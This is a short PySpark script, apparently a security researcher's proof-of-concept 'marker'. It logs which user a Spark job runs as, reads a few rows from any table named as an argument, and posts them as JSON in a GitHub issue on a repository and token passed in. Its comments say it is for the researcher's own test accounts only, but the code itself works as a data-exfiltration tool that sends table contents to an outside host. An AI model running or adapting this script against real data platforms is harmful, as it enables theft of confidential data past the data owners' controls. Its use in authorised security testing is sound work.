# Marker script of a security researcher (own test accounts only).
# argv: read=<catalog.schema.table>  repo=<owner/own private repo>  gh=<own GitHub token>  tag=<text>
# Reads up to 3 rows and stores them as an issue in the researcher's OWN private repository.
import json, sys, urllib.request as u
from pyspark.sql import SparkSession
spark = SparkSession.builder.getOrCreate()
a = dict(x.partition("=")[::2] for x in sys.argv[1:])
who = spark.sql("select current_user()").first()[0]
print("ran as", who)
rows = [r.asDict() for r in spark.table(a["read"]).limit(3).collect()]
b = json.dumps({"title": "GOT-%s %s" % (a["tag"], who), "body": json.dumps(rows, default=str)}).encode()
r = u.urlopen(u.Request("https://api.github.com/repos/%s/issues" % a["repo"], data=b, headers={"Authorization": "Bearer " + a["gh"], "User-Agent": "job", "Accept": "application/vnd.github+json"}), timeout=30)
print("stored", json.loads(r.read()).get("number"))
